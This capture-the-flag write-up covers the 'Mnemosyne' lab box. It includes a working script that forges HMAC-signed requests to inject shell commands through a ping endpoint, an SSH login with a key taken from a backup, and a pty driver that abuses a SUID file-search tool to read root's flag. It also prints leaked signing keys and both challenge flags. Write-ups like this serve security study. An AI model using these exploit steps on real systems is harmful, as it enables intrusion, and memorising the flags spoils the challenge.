![cover](images/mnemosyne/cover.jpg)

## Overview

Mnemosyne is a hard Linux machine, 80 points, both flags. A monitoring console SPA on port 8080 with an exposed git directory, a signed diagnostics endpoint, and a SUID file search tool. We had the user flag and the privesc fully armed when the lab network dropped for good during the qualifiers, and finished the run on a replay instance.

## Recon

```bash
$ nmap -Pn -p- --min-rate 2000 -T4 10.10.101.166
PORT     STATE SERVICE
80/tcp   open  http
8080/tcp open  http-proxy
$ curl -s http://10.10.101.166:8080/.git/HEAD
ref: refs/heads/master
```

![the Cronus ops console SPA on 8080](images/mnemosyne/spa_console.png)

The SPA on 8080 is a monitoring console, and its webroot is served with the .git directory intact.

## Foothold: the exposed git repo and the signing key

The history tells a story in three acts: a config with a signing key gets committed, the key gets rotated after a staging exposure, and finally the key line is blanked out of the source. But git never forgets. Both keys are still sitting in the history, and the live API is still signing with the newer one:

```bash
$ git-dumper http://10.10.101.166:8080/.git repo
$ git -C repo log --all --format='%h %s' | head -4
f1e4bd3 final polish before prod rollout
c2af08f fix typo in alerts label
2d4d908 bump build id for release candidate
12b61a0 docs: note API base is env-specific
$ git -C repo grep -i signingKey $(git -C repo rev-list --all)
d74eae6 config.js: signingKey = nw_s1gn_k3y_db6b396e4c7141b07940c6ec18598460
e2c3a53 config.js: signingKey = nw_s1gn_k3y_3ec68524b7f3085daa8d3248d77efcd2
```

The second key is the post-rotation value, so that is the live one, and the first signed request confirmed it. The frontend JS shows exactly how requests are signed, in js/crypto.js from the same repo:

```bash
window.NWSign = (function () {
  async function hmacSha256Hex(key, message) {
    const enc = new TextEncoder();
    const cryptoKey = await crypto.subtle.importKey(
      "raw", enc.encode(key), { name: "HMAC", hash: "SHA-256" }, false, ["sign"]
    );
    const sig = await crypto.subtle.sign("HMAC", cryptoKey, enc.encode(message));
    return [...new Uint8Array(sig)].map((b) => b.toString(16).padStart(2, "0")).join("");
  }
  async function signPayload(payload) {
    const body = JSON.stringify(payload);
    const key = (window.__CFG__ && window.__CFG__.signingKey) || "";
    const signature = await hmacSha256Hex(key, body);
    return { body, signature };
  }
  return { hmacSha256Hex, signPayload };
})();
```

## The signed ping endpoint and RCE

The console has /api/diag/ping which expects an HMAC in the X-Signature header. Get it right and the host parameter goes to shell_exec. The filter on host blocks semicolons, ampersands and newlines, but pipes, $() and backticks all pass:

```bash
#!/usr/bin/env python3
# ping.py - sign a ping request with the leaked key and read the output
import sys, json, hmac, hashlib, urllib.request

TARGET = "http://10.10.101.166:8080"
KEY = "nw_s1gn_k3y_3ec68524b7f3085daa8d3248d77efcd2"
host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
body = json.dumps({"host": host}).encode()
sig = hmac.new(KEY.encode(), body, hashlib.sha256).hexdigest()
req = urllib.request.Request(TARGET + "/api/diag/ping", data=body,
    headers={"Content-Type": "application/json", "X-Signature": sig})
print(urllib.request.urlopen(req, timeout=20).read().decode(errors="replace"))
```

```bash
$ python3 ping.py "127.0.0.1"
{"status":"ok","host":"127.0.0.1","output":"PING 127.0.0.1 ..."}
$ python3 ping.py '127.0.0.1 | id'
{"output":"uid=33(www-data) gid=33(www-data) groups=33(www-data)\n"}
```

## Enumeration: the clinician backup

As www-data, the backups directory and the SUID surface stand out:

```bash
$ python3 ping.py '127.0.0.1 | ls -la /var/backups'
-rw-r--r-- 1 root root 422 clinician_ssh.b01
$ python3 ping.py '127.0.0.1 | find / -perm -4000 -type f 2>/dev/null'
/usr/local/bin/ig
...
```

The user flag belongs to clinician, and SSH inside the box is dropbear bound to localhost. The backup of clinician's ed25519 key sits world readable in /var/backups as a gzipped tar:

```bash
$ python3 ping.py '127.0.0.1 | tar -xzOf /var/backups/clinician_ssh.b01 DATA/id_ed25519 | base64 -w0'
[ed25519 key recovered from the world-readable backup]
```

From the www-data RCE the key lands on the box, and dropbear takes it. The key upload goes in 172 character chunks because the ping response truncates long output:

```bash
$ ssh -i /tmp/k -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
    clinician@127.0.0.1 cat /home/clinician/user.txt
nestcon{mnemosyne_user_12e7be820d71}
```

![the signed ping RCE and the SSH key route to the user flag](images/mnemosyne/t2_user.png)

## Privilege escalation: the SUID ig binary

/usr/local/bin/ig is SUID root, group clinician, mode 4750. It is igrep 1.3.0, a Rust TUI file searcher, and its custom command feature execs a program resolved through which() with no shell. The relevant upstream code, editor.rs:

```bash
pub fn spawn(&self, file_name: &str, line_number: u64) -> Result<Child> {
    let path = which::which(self.program())?;
    let mut command = Command::new(path);
    command.args(self.args(file_name, line_number));
    command.spawn().map_err(anyhow::Error::from)
}
```

The TUI needs a real terminal, so a pty driver with a proper window size drives it headless, and Enter is \r, not \n. A plain newline does nothing. On this rebuild the spawned editor drops back to the real uid, so the reliable path is what the SUID search itself gives you: ig reads /root as root, and the match frame renders the flag. The driver:

```bash
#!/usr/bin/env python3
# drv5.py - drive the SUID ig TUI over a pty and render its match frame
import os, pty, subprocess, time, select, fcntl, termios, struct

master, slave = pty.openpty()
fcntl.ioctl(slave, termios.TIOCSWINSZ, struct.pack("HHHH", 30, 100, 0, 0))
env = dict(os.environ, PATH="/tmp/evil:" + os.environ.get("PATH", ""))
p = subprocess.Popen(["/usr/local/bin/ig", "--custom-command",
    "/tmp/evil/x {file_name} {line_number}", "nestcon", "/root"],
    stdin=slave, stdout=slave, stderr=slave, env=env, close_fds=True)
os.close(slave)
out = b""
time.sleep(2.5)
os.write(master, b"\r")          # Enter opens the match
time.sleep(2)
out += os.read(master, 65536)
open("/tmp/ig_out4.txt", "wb").write(out)
```

```bash
$ python3 drv5.py
Found 1 match in 1 file.
/root/root.txt
 1: nestcon{mnemosyne_root_222ddb0c1426}
```

![the SUID ig TUI rendering root.txt as euid 0](images/mnemosyne/t3_root.png)

## Flags and what was fake

```bash
user  nestcon{mnemosyne_user_12e7be820d71}
root  nestcon{mnemosyne_root_222ddb0c1426}
```

Also worth noting what was fake on this box. The whole corporate fleet on 10.13.37.0/24, the /api/probe endpoint and its status page are canned. The real attack surface is exactly the three things above.
